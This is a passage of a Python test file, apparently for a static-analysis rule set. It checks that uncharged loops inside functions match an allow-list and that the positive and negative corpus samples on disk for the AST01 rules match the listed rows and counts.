                # A nested function is charged when it or the function around it is.
                visit(child, child if owner is None or charged(child) else owner, inner)
            elif isinstance(child, ast.ClassDef):
                visit(child, owner, child.name)
            else:
                if isinstance(child, loops) and owner is not None and not charged(owner):
                    free.append(name)
                visit(child, owner, name)

    visit(tree, None, "")
    assert sorted(set(free) - capped) == []
    assert capped <= set(free), "a name in _UNCHARGED no longer has an uncharged loop"


def test_every_corpus_sample_of_these_rules_is_checked_here():
    listed = {"positive": {(r[0], r[1]) for r in [*POSITIVE, *SPELLINGS]},
              "negative": {(r[0], r[1]) for r in [*NEGATIVE, *HONEST]}}
    techniques = {t for rows in listed.values() for t, _ in rows}
    for kind, rows in listed.items():
        on_disk = {(t, d.name) for t in techniques if (CORPUS / kind / "AST01" / t).is_dir()
                   for d in (CORPUS / kind / "AST01" / t).iterdir() if d.is_dir()}
        assert on_disk == rows
    # RULES_CHANGELOG.md quotes these two numbers for ruleset 168.
    assert (len(listed["positive"]), len(listed["negative"])) == (25, 32)
